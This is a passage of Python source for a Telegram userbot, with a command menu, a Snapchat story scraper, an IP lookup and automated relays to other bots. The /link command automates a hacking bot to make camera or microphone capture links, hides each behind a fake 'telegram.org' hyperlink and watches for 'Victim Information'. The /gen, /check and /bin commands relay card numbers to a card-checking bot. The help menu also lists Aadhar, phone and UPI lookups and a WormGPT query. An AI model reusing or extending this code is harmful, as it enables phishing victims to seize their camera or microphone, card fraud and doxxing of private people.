# REMOVED:                         updated_msg = await client.get_messages(
# REMOVED:                             entity="@askplexbot",
# REMOVED:                             ids=bot_response.id
# REMOVED:                         )
                        
# REMOVED:                         if updated_msg and hasattr(updated_msg, 'raw_text'):
# REMOVED:                             current_text = updated_msg.raw_text
                            
# REMOVED:                             # Check if message was edited
# REMOVED:                             if current_text and current_text != last_text:
# REMOVED:                                 # Message was edited, send the new version
# REMOVED:                                 formatted_edited = f"🔮 **Perplexity AI Response (Updated):**\n\n{current_text}"
                                
# REMOVED:                                 if event.is_reply:
# REMOVED:                                     try:
# REMOVED:                                         reply_msg = await event.get_reply_message()
# REMOVED:                                         await reply_msg.reply(formatted_edited)
# REMOVED:                                     except Exception:
# REMOVED:                                         await client.send_message(event.chat_id, formatted_edited)
# REMOVED:                                 else:
# REMOVED:                                     await client.send_message(event.chat_id, formatted_edited)
                                
# REMOVED:                                 last_text = current_text
# REMOVED:                     except Exception:
# REMOVED:                         pass
                        
# REMOVED:                 except Exception:
# REMOVED:                     pass

# REMOVED:     except Exception as e:
# REMOVED:         try:
# REMOVED:             await safe_edit(progress_msg, f"❗ Perplexity query failed: {e}")
# REMOVED:         except:
# REMOVED:             await client.send_message(event.chat_id, f"❗ Perplexity query failed: {e}")


# ====== Help command (/he) showing all features ======
@client.on(events.NewMessage(pattern=r'^/he\s*$', outgoing=True))
async def handle_help_command(event):
    if not await is_owner(event):
        return

    help_text = """
🤖 **USERBOT FEATURES & COMMANDS**

**🎨 AI & GENERATION:**
• `/i [prompt]` - Generate AI image
• `/a [text]` - Generate audio/speech
• `/write [text]` - Convert to handwriting

**🔍 SEARCH & INFO:**
• `/search [query]` - Web search
• `/worm [query]` - WormGPT AI query  
• `/per [query]` - Perplexity AI query
• `/wiki [query]` - Get Wikipedia PDF
• `/g [query]` - Search groups
• `/c [query]` - Search channels
• `/b [query]` - Search bots
• `/f [query]` - Search films
• `/r [query]` - Search replies
• `/right` - Navigate forward
• `/left` - Navigate backward
• `hack @username` - User info lookup
• `/snap [username]` - Snapchat lookup

**📥 DOWNLOADS:**
• `/yt [link]` - YouTube 360p download
• `/ig [link]` - Instagram download
• `/tw [link]` - Twitter download
• `/te [link]` - Terabox download
• `/story [link]` - Story download
• `/m [song]` - Music search & download
• `/get` - Special video download
• `/sn [username]` - Snapchat stories download (15 items)
• `/load` - Load more Snapchat content

**🌐 TRANSLATION:**
• `/translate [lang] [text]` - Translate text
• `/ch [text]` - Chinese translation
• `/ru [text]` - Russian translation
• `/en [text]` - English translation

**📬 TEMP EMAIL:**
• `/mail` - Generate new temp email
• `/view` - View inbox
• `/em` - Exit mail

**🔐 OSINT TOOLS:**
• `/num [number]` - Phone lookup
• `/upi [id]` - UPI details
• `/vehicle [number]` - Vehicle info
• `/aadhar [number]` - Aadhar lookup
• `/ifsc [code]` - IFSC details

**👥 GROUP MANAGEMENT:**
• `ban` - Ban user (reply/mention)
• `unban` - Unban user
• `mute` - Mute user
• `unmute` - Unmute user
• `promote` - Promote to admin
• `demote` - Remove admin
• `leave` - Leave group/channel
• `check ✅` - List admins

**💬 USER MANAGEMENT:**
• `Approved ✅` - Approve user for DM
• `block` - Block & delete history
• `(@username): "message"` - Custom reply
• `/sc @username [msg]` - Schedule message

**⭐ TELEGRAM STARS:**
• `/set [amount]` - Enable stars payment
• `/rem` - Disable stars payment
• `/stars` - Check payment status
• `/addpaid [user_id]` - Add paid user

**🛡️ FOCUS PROTECTION:**
• `/protection on from [delay] to [duration]` - Schedule protection
• `/protection off` - Cancel protection
• `/protection status` - Check status

**ℹ️ UTILITIES:**
• `*` - Delete last 100 messages
• `hi` - Animated greeting
• `ID` or `ID @username` - Get user ID
• `u : [username]` - Change username
• `skip` - Skip song (placeholder)

**💡 TIP:** Most commands work in reply mode for context!
    """

    try:
        # Send help message
        await event.reply(help_text)
        
        # Delete the command message
        await event.delete()
    except Exception as e:
        await event.reply(f"❗ Failed to show help: {e}")


# ====== Snapchat Story Downloader Feature (/sn, /load) ======
SNAPCHAT_SESSION_PATH = os.path.join(BASE_DIR, "snapchat_session.json")
SNAPCHAT_DOWNLOADS_DIR = os.path.join(os.getcwd(), "snapchat_downloads")
os.makedirs(SNAPCHAT_DOWNLOADS_DIR, exist_ok=True)

def load_snapchat_session():
    """Load last snapchat username session"""
    return load_json(SNAPCHAT_SESSION_PATH, {})

def save_snapchat_session(username: str, page_number: int = 1):
    """Save snapchat session for /load command"""
    data = {
        "username": username,
        "page_number": page_number,
        "timestamp": time.time()
    }
    save_json(SNAPCHAT_SESSION_PATH, data)

async def cleanup_snapchat_files(delay_minutes: int = 5):
    """Auto-cleanup downloaded files after delay"""
    await asyncio.sleep(delay_minutes * 60)
    try:
        for file in os.listdir(SNAPCHAT_DOWNLOADS_DIR):
            file_path = os.path.join(SNAPCHAT_DOWNLOADS_DIR, file)
            try:
                if os.path.isfile(file_path):
                    os.remove(file_path)
            except Exception as e:
                print(f"⚠️ Could not delete {file}: {e}")
        print(f"🗑️ Cleaned up snapchat downloads after {delay_minutes} minutes")
    except Exception as e:
        print(f"⚠️ Cleanup error: {e}")

async def download_snapchat_stories(username: str, load_more: bool = False):
    """
    Download Snapchat stories from sn.storyclone.com
    Returns: (success, message, file_paths)
    """
    from playwright.async_api import async_playwright, TimeoutError as PlaywrightTimeout
    
    downloaded_files = []
    
    try:
        async with async_playwright() as p:
            # Launch browser in headless mode
            browser = await p.chromium.launch(
                headless=True,
                args=['--no-sandbox', '--disable-setuid-sandbox']
            )
            context = await browser.new_context(
                viewport={'width': 1920, 'height': 1080}
            )
            page = await context.new_page()
            
            # Navigate to website
            try:
                await page.goto('https://sn.storyclone.com/', timeout=30000)
                await asyncio.sleep(2)
            except Exception as e:
                await browser.close()
                return (False, f"❌ Website unreachable: {str(e)[:50]}", [])
            
            # Enter username in search field
            try:
                search_input = await page.wait_for_selector('input[type="text"], input[placeholder*="username"]', timeout=10000)
                await search_input.fill(username)
                await asyncio.sleep(1)
            except Exception as e:
                await browser.close()
                return (False, f"❌ Could not find search field: {str(e)[:50]}", [])
            
            # Click search button
            try:
                search_button = await page.wait_for_selector('button:has-text("SEARCH"), button:has-text("Search")', timeout=5000)
                await search_button.click()
                await asyncio.sleep(2)
            except Exception:
                # Try alternative selectors
                try:
                    await page.keyboard.press('Enter')
                    await asyncio.sleep(2)
                except Exception as e:
                    await browser.close()
                    return (False, f"❌ Could not search: {str(e)[:50]}", [])
            
            # Wait for ad to appear (5 seconds)
            await asyncio.sleep(5)
            
            # Close ad if present
            try:
                # Look for close button (yellow "Close" button)
                close_selectors = [
                    'button:has-text("Close")',
                    'button:has-text("close")',
                    'button:has-text("CLOSE")',
                    '.close-button',
                    '[class*="close"]',
                    'button[aria-label*="close"]'
                ]
                
                for selector in close_selectors:
                    try:
                        close_btn = await page.wait_for_selector(selector, timeout=3000)
                        if close_btn:
                            await close_btn.click()
                            await asyncio.sleep(1)
                            break
                    except:
                        continue
            except Exception:
                pass  # Continue even if ad close fails
            
            # Scroll down to load content
            await page.evaluate('window.scrollTo(0, document.body.scrollHeight)')
            await asyncio.sleep(2)
            
            # If load_more is True, click load more button
            if load_more:
                try:
                    load_more_btn = await page.wait_for_selector('button:has-text("load more"), button:has-text("Load More"), button:has-text("LOAD MORE")', timeout=5000)
                    await load_more_btn.click()
                    await asyncio.sleep(3)
                except Exception:
                    pass  # No load more button available
            
            # Find all download buttons/links
            download_count = 0
            max_downloads = 15
            
            try:
                # Look for download icons/buttons
                download_selectors = [
                    'a[download]',
                    'button:has-text("download")',
                    '[class*="download"]',
                    'a[href*="download"]',
                    'svg[class*="download"]'
                ]
                
                download_elements = []
                for selector in download_selectors:
                    try:
                        elements = await page.query_selector_all(selector)
                        if elements:
                            download_elements.extend(elements)
                    except:
                        continue
                
                # Limit to first 15 items
                download_elements = download_elements[:max_downloads]
                
                if not download_elements:
                    await browser.close()
                    return (False, f"❌ No content found for username: {username}", [])
                
                # Download files
                for idx, element in enumerate(download_elements):
                    try:
                        # Get the href or trigger download
                        href = await element.get_attribute('href')
                        
                        if href and href.startswith('http'):
                            # Direct download link
                            async with page.expect_download(timeout=30000) as download_info:
                                await element.click()
                                download = await download_info.value
                                
                                # Save file
                                file_name = f"{username}_{int(time.time())}_{idx+1}.jpg"
                                file_path = os.path.join(SNAPCHAT_DOWNLOADS_DIR, file_name)
                                await download.save_as(file_path)
                                downloaded_files.append(file_path)
                                download_count += 1
                        else:
                            # Try clicking to trigger download
                            async with page.expect_download(timeout=10000) as download_info:
                                await element.click()
                                download = await download_info.value
                                
                                file_name = f"{username}_{int(time.time())}_{idx+1}.jpg"
                                file_path = os.path.join(SNAPCHAT_DOWNLOADS_DIR, file_name)
                                await download.save_as(file_path)
                                downloaded_files.append(file_path)
                                download_count += 1
                        
                        await asyncio.sleep(0.5)  # Small delay between downloads
                        
                        if download_count >= max_downloads:
                            break
                    
                    except PlaywrightTimeout:
                        continue
                    except Exception as e:
                        print(f"⚠️ Download error for item {idx+1}: {str(e)[:50]}")
                        continue
                
            except Exception as e:
                await browser.close()
                return (False, f"❌ Download error: {str(e)[:100]}", downloaded_files)
            
            await browser.close()
            
            if download_count == 0:
                return (False, f"❌ Could not download any content for: {username}", [])
            
            # Check if more content available
            has_more = download_count >= max_downloads
            
            return (True, f"✅ Downloaded {download_count} items for @{username}", downloaded_files, has_more)
    
    except Exception as e:
        return (False, f"❌ Browser error: {str(e)[:100]}", [])

# ====== /sn command - Snapchat Story Downloader ======
@client.on(events.NewMessage(pattern=r'^/sn\s+(.+)$', outgoing=True))
async def handle_snapchat_download(event):
    if not await is_owner(event):
        return
    
    username = event.pattern_match.group(1).strip().lstrip('@')
    
    if not username:
        await event.reply("❌ Usage: `/sn <username>`\nExample: `/sn johndoe`")
        return
    
    # Delete command
    await event.delete()
    
    # Show processing animation
    progress_frames = [
        ("📸 Connecting to Snapchat", 10),
        ("🔍 Searching for user", 30),
        ("⏳ Waiting for ad", 50),
        ("🎯 Finding content", 70),
        ("⬇️ Downloading", 90)
    ]
    
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} {progress_frames[0][0]}... {progress_frames[0][1]}%\n{progress_bar(progress_frames[0][1])}"
    )
    
    # Animate first few frames
    for frame_text, pct in progress_frames[1:3]:
        color = YELLOW if pct < 67 else GREEN
        await safe_edit(progress_msg, f"{color} {frame_text}... {pct}%\n{progress_bar(pct)}")
        await asyncio.sleep(1)
    
    # Start download
    success, message, files, *has_more_data = await download_snapchat_stories(username, load_more=False)
    has_more = has_more_data[0] if has_more_data else False
    
    # Final animation frames
    for frame_text, pct in progress_frames[3:]:
        color = GREEN
        await safe_edit(progress_msg, f"{color} {frame_text}... {pct}%\n{progress_bar(pct)}")
        await asyncio.sleep(0.5)
    
    # Delete progress message
    await progress_msg.delete()
    
    if not success:
        await client.send_message(event.chat_id, message)
        return
    
    # Save session for /load command
    save_snapchat_session(username, page_number=1)
    
    # Send downloaded files
    if files:
        try:
            for file_path in files:
                try:
                    await client.send_file(event.chat_id, file_path)
                    await asyncio.sleep(0.5)
                except Exception as e:
                    print(f"⚠️ Could not send file {file_path}: {e}")
            
            # Send summary with load more option
            summary = f"{message}\n\n"
            if has_more:
                summary += "📦 **More content available!**\n"
                summary += "💡 Use `/load` command to download more items."
            else:
                summary += "✅ All available content downloaded!"
            
            await client.send_message(event.chat_id, summary)
            
            # Schedule cleanup after 5 minutes
            client.loop.create_task(cleanup_snapchat_files(delay_minutes=5))
        
        except Exception as e:
            await client.send_message(event.chat_id, f"❌ Error sending files: {e}")
    else:
        await client.send_message(event.chat_id, "❌ No files downloaded")

# ====== /load command - Load more Snapchat content ======
@client.on(events.NewMessage(pattern=r'^/load\s*$', outgoing=True))
async def handle_snapchat_load_more(event):
    if not await is_owner(event):
        return
    
    # Load session
    session = load_snapchat_session()
    
    if not session or 'username' not in session:
        await event.reply("❌ No active session found!\n\n💡 First use `/sn <username>` to start downloading.")
        return
    
    username = session['username']
    page_number = session.get('page_number', 1) + 1
    
    # Check if session is expired (older than 1 hour)
    session_age = time.time() - session.get('timestamp', 0)
    if session_age > 3600:  # 1 hour
        await event.reply(f"❌ Session expired for @{username}\n\n💡 Please start fresh with `/sn {username}`")
        return
    
    # Delete command
    await event.delete()
    
    # Show processing animation
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} Loading more content for @{username}... 20%\n{progress_bar(20)}"
    )
    
    await asyncio.sleep(1)
    await safe_edit(progress_msg, f"{YELLOW} Downloading more items... 60%\n{progress_bar(60)}")
    
    # Download with load_more=True
    success, message, files, *has_more_data = await download_snapchat_stories(username, load_more=True)
    has_more = has_more_data[0] if has_more_data else False
    
    await safe_edit(progress_msg, f"{GREEN} Finalizing... 100%\n{progress_bar(100)}")
    await asyncio.sleep(0.5)
    
    # Delete progress message
    await progress_msg.delete()
    
    if not success:
        await client.send_message(event.chat_id, message)
        return
    
    # Update session
    save_snapchat_session(username, page_number=page_number)
    
    # Send downloaded files
    if files:
        try:
            for file_path in files:
                try:
                    await client.send_file(event.chat_id, file_path)
                    await asyncio.sleep(0.5)
                except Exception as e:
                    print(f"⚠️ Could not send file {file_path}: {e}")
            
            # Send summary
            summary = f"{message}\n\n"
            if has_more:
                summary += "📦 **More content may be available!**\n"
                summary += "💡 Use `/load` again to continue downloading."
            else:
                summary += "✅ All available content downloaded!"
            
            await client.send_message(event.chat_id, summary)
            
            # Schedule cleanup after 5 minutes
            client.loop.create_task(cleanup_snapchat_files(delay_minutes=5))
        
        except Exception as e:
            await client.send_message(event.chat_id, f"❌ Error sending files: {e}")
    else:
        await client.send_message(event.chat_id, "❌ No new files downloaded")


# ====== NEW FEATURE: /ip Command - IP Information Lookup ======
@client.on(events.NewMessage(pattern=r'^/ip\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\s*$', outgoing=True))
async def handle_ip_command(event):
    """
    NEW FEATURE: /ip <ip_address>
    Fetches IP information from http://ip-api.com/json/{ip_address}
    and sends the formatted response to owner
    """
    # Only owner can use this command
    if not await is_owner(event):
        return

    ip_address = event.pattern_match.group(1).strip()
    
    # Delete command message
    await event.delete()

    # Show progress
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🌐 Fetching IP information... 10%\n{progress_bar(10)}"
    )

    try:
        # Update progress
        await asyncio.sleep(0.5)
        await safe_edit(progress_msg, f"{YELLOW} 🔍 Querying IP-API.com... 40%\n{progress_bar(40)}")

        # Fetch data from IP-API (free plan = HTTP only)
        api_url = f"http://ip-api.com/json/{ip_address}"
        response = requests.get(api_url, timeout=10)
        
        if response.status_code != 200:
            await safe_edit(progress_msg, f"{RED} ❌ API request failed with status code {response.status_code}")
            return

        data = response.json()

        # Update progress
        await safe_edit(progress_msg, f"{GREEN} 📊 Processing data... 80%\n{progress_bar(80)}")
        await asyncio.sleep(0.5)

        # Check if request was successful
        if data.get("status") != "success":
            error_msg = data.get("message", "Unknown error")
            await safe_edit(progress_msg, f"{RED} ❌ API Error: {error_msg}")
            return

        # Format the response beautifully
        formatted_response = f"""🌐 **IP Information**

**Query:** `{data.get('query', 'N/A')}`
**Status:** {GREEN} {data.get('status', 'N/A')}

📍 **Location Details:**
• **Continent:** {data.get('continent', 'N/A')} ({data.get('continentCode', 'N/A')})
• **Country:** {data.get('country', 'N/A')} ({data.get('countryCode', 'N/A')})
• **Region:** {data.get('regionName', 'N/A')} ({data.get('region', 'N/A')})
• **City:** {data.get('city', 'N/A')}
• **District:** {data.get('district', 'N/A') or 'Not available'}
• **ZIP Code:** {data.get('zip', 'N/A')}

🗺️ **Coordinates:**
• **Latitude:** {data.get('lat', 'N/A')}
• **Longitude:** {data.get('lon', 'N/A')}

⏰ **Timezone:**
• **Timezone:** {data.get('timezone', 'N/A')}
• **Offset:** {data.get('offset', 'N/A')} seconds
• **Currency:** {data.get('currency', 'N/A')}

🌐 **Network Information:**
• **ISP:** {data.get('isp', 'N/A')}
• **Organization:** {data.get('org', 'N/A')}
• **AS:** {data.get('as', 'N/A')}
• **AS Name:** {data.get('asname', 'N/A')}
"""

        # Delete progress and send final result
        await progress_msg.delete()
        await client.send_message(event.chat_id, formatted_response)

    except requests.exceptions.Timeout:
        await safe_edit(progress_msg, f"{RED} ⏱️ Request timed out. Please try again.")
    except requests.exceptions.RequestException as e:
        await safe_edit(progress_msg, f"{RED} ❌ Network error: {str(e)[:100]}")
    except json.JSONDecodeError:
        await safe_edit(progress_msg, f"{RED} ❌ Failed to parse API response")
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ Unexpected error: {str(e)[:100]}")


# ====== ENHANCED: /link command - Mobile Hacking SG Bot Integration with Active Monitoring ======
@client.on(events.NewMessage(pattern=r'^/link\s+(front|back|micro)\s*$', outgoing=True))
async def handle_link_command(event):
    """
    ENHANCED: Now includes active monitoring for "✅Victim Information"
    Returns ONLY the masked link - clean response
    """
    if not await is_owner(event):
        return

    mode = event.pattern_match.group(1).strip().lower()
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, f"⏳ Generating...")

    try:
        async with client.conversation("@Mobile_hacking_SG_bot", timeout=180) as conv:
            await conv.send_message("/start")
            await asyncio.sleep(3)

            initial_response = await conv.get_response(timeout=15)
            if not initial_response or not getattr(initial_response, "buttons", None):
                await safe_edit(progress_msg, f"{RED} ❌ No response.")
                return

            # Click Start Hack
            start_hack_clicked = False
            for row_idx, row in enumerate(initial_response.buttons):
                for col_idx, btn in enumerate(row):
                    if "start hack" in getattr(btn, "text", "").lower():
                        await initial_response.click(row_idx, col_idx)
                        start_hack_clicked = True
                        break
                if start_hack_clicked:
                    break

            if not start_hack_clicked:
                await safe_edit(progress_msg, f"{RED} ❌ Button not found.")
                return

            await asyncio.sleep(3)

            # Wait for hack menu
            hack_menu_msg = None
            deadline = time.time() + 20
            while time.time() < deadline:
                messages = await client.get_messages("@Mobile_hacking_SG_bot", limit=5)
                for msg in messages:
                    if msg and getattr(msg, "buttons", None):
                        if "hack menu" in getattr(msg, "raw_text", "").lower():
                            hack_menu_msg = msg
                            break
                if hack_menu_msg:
                    break
                await asyncio.sleep(2)

            if not hack_menu_msg:
                await safe_edit(progress_msg, f"{RED} ❌ Menu not found.")
                return

            # Click mode
            button_map = {"front": ["front camera", "📸"], "back": ["back camera", "📱"], "micro": ["microphone", "🎤"]}
            keywords = button_map.get(mode, [])
            option_clicked = False
            for row_idx, row in enumerate(hack_menu_msg.buttons):
                for col_idx, btn in enumerate(row):
                    if any(k in getattr(btn, "text", "").lower() for k in keywords):
                        await hack_menu_msg.click(row_idx, col_idx)
                        option_clicked = True
                        break
                if option_clicked:
                    break

            if not option_clicked:
                await safe_edit(progress_msg, f"{RED} ❌ Option not found.")
                return

            await asyncio.sleep(3)

            # Wait for create link button
            create_link_msg = None
            deadline = time.time() + 20
            while time.time() < deadline:
                messages = await client.get_messages("@Mobile_hacking_SG_bot", limit=5)
                for msg in messages:
                    if msg and getattr(msg, "buttons", None):
                        # Check if any button contains "create" or "tracking" or "link"
                        for row in msg.buttons:
                            for btn in row:
                                btn_text = getattr(btn, "text", "").lower()
                                if "create" in btn_text and ("link" in btn_text or "track" in btn_text):
                                    create_link_msg = msg
                                    break
                                # Also check for link icon
                                if "🖇" in btn_text or "🔗" in btn_text:
                                    create_link_msg = msg
                                    break
                            if create_link_msg:
                                break
                    if create_link_msg:
                        break
                if create_link_msg:
                    break
                await asyncio.sleep(2)

            if not create_link_msg:
                await safe_edit(progress_msg, f"{RED} ❌ Create button not found.")
                return

            # Click create tracking link button
            link_clicked = False
            for row_idx, row in enumerate(create_link_msg.buttons):
                for col_idx, btn in enumerate(row):
                    btn_text = getattr(btn, "text", "").lower()
                    if "create tracking link" in btn_text or "🖇" in btn_text or "create" in btn_text:
                        await create_link_msg.click(row_idx, col_idx)
                        link_clicked = True
                        break
                if link_clicked:
                    break

            if not link_clicked:
                await safe_edit(progress_msg, f"{RED} ❌ Click failed.")
                return

            # Wait for input prompt after button click
            await asyncio.sleep(4)
            
            # Now bot should be waiting for URL input
            # Find the "🌐 Enter Your URL" message to reply to it
            prompt_message = None
            deadline = time.time() + 15
            while time.time() < deadline:
                messages = await client.get_messages("@Mobile_hacking_SG_bot", limit=5)
                for msg in messages:
                    text = getattr(msg, "raw_text", "")
                    if "enter" in text.lower() and "url" in text.lower():
                        prompt_message = msg
                        break
                if prompt_message:
                    break
                await asyncio.sleep(2)
            
            if not prompt_message:
                await safe_edit(progress_msg, f"{RED} ❌ URL prompt not found.")
                return
            
            # Simulate pasting link in keyboard (delay to make it natural)
            await asyncio.sleep(2)
            
            # Reply to the "Enter Your URL" message with the link
            await client.send_message(
                "@Mobile_hacking_SG_bot",
                "https://telegram.org/",
                reply_to=prompt_message.id
            )
            
            # Wait for bot response
            await asyncio.sleep(5)

            # Get tracking URL
            tracking_response = None
            deadline = time.time() + 25
            while time.time() < deadline:
                messages = await client.get_messages("@Mobile_hacking_SG_bot", limit=5)
                for msg in messages:
                    text = getattr(msg, "raw_text", "")
                    if "tracking links generated" in text.lower() or "shortened url" in text.lower():
                        tracking_response = msg
                        break
                if tracking_response:
                    break
                await asyncio.sleep(2)

            if not tracking_response:
                await safe_edit(progress_msg, f"{RED} ❌ No response.")
                return

            # Extract URL
            import re
            response_text = getattr(tracking_response, "raw_text", "")
            matches = re.findall(r'https?://(?:tinyurl\.com|is\.gd)/[A-Za-z0-9]+', response_text)

            if not matches:
                await safe_edit(progress_msg, f"{RED} ❌ No URL found.")
                return

            tracking_url = matches[0]
            masked_link = f'<a href="{tracking_url}">https://telegram.org/</a>'

            # Delete progress and send ONLY masked link
            await progress_msg.delete()
            await client.send_message(event.chat_id, masked_link, parse_mode='html', link_preview=False)
            
            # NEW: Send monitoring notification
            await client.send_message(
                event.chat_id, 
                f"{GREEN} ✅ **Monitoring Active!**\n\n"
                f"📡 Now actively monitoring for \"✅Victim Information\"\n"
                f"📬 Results will be sent to Saved Messages automatically"
            )

            # 🔥 REALLY start background monitoring here
            # taaki ye 24x7 @Mobile_hacking_SG_bot ko check kare
            global monitoring_bot_active
            if not monitoring_bot_active:
                monitoring_bot_active = True
                # background task start
                client.loop.create_task(monitor_bot_for_victim_info())

    except Exception as e:
        try:
            await safe_edit(progress_msg, f"{RED} ❌ Error.")
        except:
            pass


# ====== GADGETCC BOT COMMANDS - /gen, /check, /bin ======
GADGETCC_BOT = "@gadgetcc_bot"

GADGET_HEADER = "╭─➤ 𝗚𝗔𝗗𝗚𝗘𝗧-𝗖𝗛𝗘𝗖𝗞𝗘𝗥 (API Mode)"
BIN_HEADER = "🏦 BIN Details"


async def _wait_for_final_edit(bot_username: str, base_msg, max_wait: int = 25):
    """
    Common helper:
    - base_msg: jo pehli baar bot ne reply kiya
    - max_wait: itne seconds tak edited version track karega
    - jo latest text hoga vo return karega (Message object)
    """
    final_msg = base_msg
    last_text = (base_msg.raw_text or "").strip()
    deadline = time.time() + max_wait

    while time.time() < deadline:
        await asyncio.sleep(2)
        try:
            updated = await client.get_messages(bot_username, ids=base_msg.id)
        except Exception:
            continue

        if not updated:
            continue

        new_text = (updated.raw_text or "").strip()
        if new_text and new_text != last_text:
            final_msg = updated
            last_text = new_text

    return final_msg


@client.on(events.NewMessage(pattern=r'^/gen\s+(.+)$', outgoing=True))
async def handle_gen_command(event):
    """
    /gen <cc_number>
    Remote checker bot ko /gen bhejta hai,
    pehle reply + uske edits track karke final updated result hi owner ko bhejta hai.
    """
    if not await is_owner(event):
        return

    cc_number = event.pattern_match.group(1).strip()
    if not cc_number:
        await event.reply(f"{RED} ❗ CC number missing.")
        return

    # Command message hide
    await event.delete()

    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🔄 Generating result...\n{progress_bar(30)}"
    )

    try:
        # 1) Conversation start karo aur pehla reply pakdo
        async with client.conversation(GADGETCC_BOT, timeout=120) as conv:
            await conv.send_message(f"/gen {cc_number}")

            await safe_edit(
                progress_msg,
                f"{YELLOW} ⏳ Response ka intezaar ho raha hai...\n{progress_bar(60)}"
            )

            try:
                bot_msg = await conv.get_response(timeout=60)
            except asyncio.TimeoutError:
                await safe_edit(
                    progress_msg,
                    f"{RED} 🟥 Time-out.\n"
                    f"⏱️ 60 seconds ke andar koi reply nahi mila."
                )
                await asyncio.sleep(2)
                try:
                    await progress_msg.delete()
                except Exception:
                    pass
                return

        # 2) Ab isi message ke edits track karo (final result ke liye)
        final_msg = await _wait_for_final_edit(GADGETCC_BOT, bot_msg, max_wait=25)

        # 3) Progress hatao aur clean result bhejo
        try:
            await progress_msg.delete()
        except Exception:
            pass

        final_text = (final_msg.raw_text or "").strip()
        if not final_text:
            await client.send_message(
                event.chat_id,
                f"{RED} ❌ Reply empty tha."
            )
            return

        # Professional colourful forward
        pretty = (
            f"🟩 **Generated Result**\n"
            f"{'█'*20}\n\n"
            f"{final_text}"
        )

        try:
            await client.send_message(
                event.chat_id,
                pretty,
                formatting_entities=final_msg.entities
            )
        except Exception:
            await client.send_message(event.chat_id, pretty)

    except Exception as e:
        try:
            await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:120]}")
        except Exception:
            await client.send_message(event.chat_id, f"{RED} ❌ Error: {str(e)[:120]}")


@client.on(events.NewMessage(pattern=r'^/check\s*$', outgoing=True))
async def handle_check_command(event):
    """
    /check
    - Last GADGET-CHECKER result (API Mode) dhoondta hai bot ke chat me
    - usi message pe reply me /check bhejta hai
    - /check ka pehla reply + uska edited final version track karke
      final updated result owner ko bhejta hai.
    """
    if not await is_owner(event):
        return

    # Command message hide
    await event.delete()

    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🔄 Previous result analyze kiya ja raha hai..."
    )

    try:
        # 1) Last GADGET-CHECKER header wali message dhoondo
        await safe_edit(
            progress_msg,
            f"{YELLOW} 🔍 Latest generated result dhoond rahe hain..."
        )
        last_bot_msg = None

        async for msg in client.iter_messages(GADGETCC_BOT, limit=50):
            if msg.out:
                continue
            txt = (msg.raw_text or "").strip()
            if not txt:
                continue

            upper_txt = txt.upper()
            if ("GADGET" in upper_txt and "CHECKER" in upper_txt and "API" in upper_txt) or (GADGET_HEADER in txt):
                last_bot_msg = msg
                break

        if not last_bot_msg:
            await safe_edit(
                progress_msg,
                f"{RED} ❌ Koi previous result nahi mila.\n"
                f"ℹ️ Pehle /gen se ek result generate karo."
            )
            await asyncio.sleep(2)
            try:
                await progress_msg.delete()
            except Exception:
                pass
            return

        # 2) Us message pe reply ke sath /check bhejo
        await safe_edit(
            progress_msg,
            f"{YELLOW} 📤 Verification start ho rahi hai..."
        )

        async with client.conversation(GADGETCC_BOT, timeout=120) as conv:
            await conv.send_message("/check", reply_to=last_bot_msg.id)

            await safe_edit(
                progress_msg,
                f"{YELLOW} ⏳ Verification response ka intezaar hai...\n{progress_bar(60)}"
            )

            try:
                bot_msg = await conv.get_response(timeout=60)
            except asyncio.TimeoutError:
                await safe_edit(
                    progress_msg,
                    f"{RED} 🟥 Time-out.\n"
                    f"⏱️ Verification ka reply time par nahi mila."
                )
                await asyncio.sleep(2)
                try:
                    await progress_msg.delete()
                except Exception:
                    pass
                return

        # 3) Pehle aksar "⏳ Starting analysis..." aata hai
        #    Ab isi message ke edits ko track karenge 30 sec tak
        final_msg = await _wait_for_final_edit(GADGETCC_BOT, bot_msg, max_wait=30)

        # 4) Progress hatao aur clean final result bhejo
        try:
            await progress_msg.delete()
        except Exception:
            pass

        final_text = (final_msg.raw_text or "").strip()
        if not final_text:
            await client.send_message(
                event.chat_id,
                f"{RED} 🟥 Verification ka valid reply nahi mila."
            )
            return

        pretty = (
            f"🟦 **Verification Result (/check)**\n"
            f"{'█'*20}\n\n"
            f"{final_text}"
        )

        try:
            await client.send_message(
                event.chat_id,
                pretty,
                formatting_entities=final_msg.entities
            )
        except Exception:
            await client.send_message(event.chat_id, pretty)

    except Exception as e:
        try:
            await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:120]}")
        except Exception:
            await client.send_message(event.chat_id, f"{RED} ❌ Error: {str(e)[:120]}")


@client.on(events.NewMessage(pattern=r'^/bin\s+(\d{6,})\s*$', outgoing=True))
async def handle_bin_command(event):
    """
    /bin <6+ digits>
    Remote checker bot ko /bin bhejta hai,
    pehle reply + uske edits track karke final "BIN Details" style result
    owner ko bhejta hai.
    """
    if not await is_owner(event):
        return

    bin_number = event.pattern_match.group(1).strip()
    if len(bin_number) < 6:
        await event.reply(f"{RED} ❗ Please minimum 6 digits ka BIN do.")
        return

    # Command message hide
    await event.delete()

    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🔄 BIN lookup start ho raha hai...\n{progress_bar(30)}"
    )

    try:
        # 1) /bin send karo
        async with client.conversation(GADGETCC_BOT, timeout=120) as conv:
            await conv.send_message(f"/bin {bin_number}")

            await safe_edit(
                progress_msg,
                f"{YELLOW} ⏳ BIN details ka intezaar hai...\n{progress_bar(60)}"
            )

            try:
                bot_msg = await conv.get_response(timeout=60)
            except asyncio.TimeoutError:
                await safe_edit(
                    progress_msg,
                    f"{RED} 🟥 Time-out.\n"
                    f"⏱️ BIN details ka reply time par nahi mila."
                )
                await asyncio.sleep(2)
                try:
                    await progress_msg.delete()
                except Exception:
                    pass
                return

        # 2) Ab isi message ke edits ko 25 sec tak check karenge
        final_msg = await _wait_for_final_edit(GADGETCC_BOT, bot_msg, max_wait=25)

        # 3) Progress hataa do
        try:
            await progress_msg.delete()
        except Exception:
            pass

        final_text = (final_msg.raw_text or "").strip()
        if not final_text:
            await client.send_message(
                event.chat_id,
                f"{RED} ❌ BIN reply empty tha."
            )
            return

        # Expected header check (optional)
        upper_txt = final_text.upper()
